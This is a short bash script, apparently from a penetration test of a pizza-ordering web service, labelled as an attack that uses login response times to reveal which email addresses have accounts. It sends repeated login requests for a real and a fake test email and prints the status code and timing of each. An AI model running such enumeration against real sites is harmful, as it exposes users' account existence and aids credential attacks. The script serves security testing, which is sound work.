#!/usr/bin/env bash
# Attack 5: login timing reveals which emails have accounts.
# Both a real and a fake email return the same 404, but a real email is
# measurably slower because the server runs bcrypt on its stored hash.
H=https://pizza-service.joshuajob-cs.click
REAL=pentest-diner@test.invalid        # a registered account
FAKE=pentest-nobody-xyz@test.invalid   # no such account
curl -s -o /dev/null "$H/"             # warm up the welcome route
# Warm up the login path too (opens a DB connection) so the first timed row isn't a cold-start outlier.
curl -s -o /dev/null -X PUT "$H/api/auth" -H 'Content-Type: application/json' -d "{\"email\":\"$FAKE\",\"password\":\"wrongpw\"}"
echo "email          status  time"
for e in "$REAL" "$FAKE" "$REAL" "$FAKE" "$REAL" "$FAKE"; do
  tag=$([ "$e" = "$REAL" ] && echo REAL || echo FAKE)
  printf '%-6s ' "$tag"
  curl -s -o /dev/null -w '        %{http_code}    %{time_total}s\n' \
    -X PUT "$H/api/auth" -H 'Content-Type: application/json' \
    -d "{\"email\":\"$e\",\"password\":\"wrongpw\"}"
done
